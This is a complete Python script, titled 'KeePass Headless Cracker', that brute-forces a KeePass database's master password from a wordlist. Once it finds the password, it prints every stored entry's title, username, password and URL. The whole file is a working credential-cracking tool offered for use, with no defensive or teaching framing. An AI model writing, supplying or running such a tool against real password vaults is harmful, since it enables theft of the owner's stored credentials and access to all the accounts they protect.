import argparse
import sys
from pykeepass import PyKeePass
from pykeepass.exceptions import CredentialsError

def main():
    parser = argparse.ArgumentParser(description="KeePass Headless Cracker")
    parser.add_argument("-d", "--database", required=True, help="Path to kdbx file")
    parser.add_argument("-w", "--wordlist", required=True, help="Path to wordlist")
    parser.add_argument("-k", "--keyfile", help="Path to keyfile (optional)")
    args = parser.parse_args()

    print(f"[*] Targeting: {args.database}")
    
    try:
        with open(args.wordlist, 'r', encoding='latin-1') as f:
            for count, line in enumerate(f, 1):
                password = line.strip()
                if count % 100 == 0:
                    print(f"[*] Tested {count} passwords...", end='\r')
                
                try:
                    kp = PyKeePass(args.database, password=password, keyfile=args.keyfile)
                    print(f"\n\n[!] SUCCESS! Password found: {password}\n" + "-"*40)
                    for entry in kp.entries:
                        print(f"Title: {entry.title}\nUser:  {entry.username}\nPass:  {entry.password}\nURL:   {entry.url}\n" + "-"*40)
                    sys.exit(0)
                except CredentialsError:
                    continue
                except Exception:
                    continue
    except FileNotFoundError:
        print(f"[!] Error: Wordlist or Database file not found.")
    
    print("\n[!] Wordlist exhausted. No match found.")

if __name__ == "__main__":
    main()
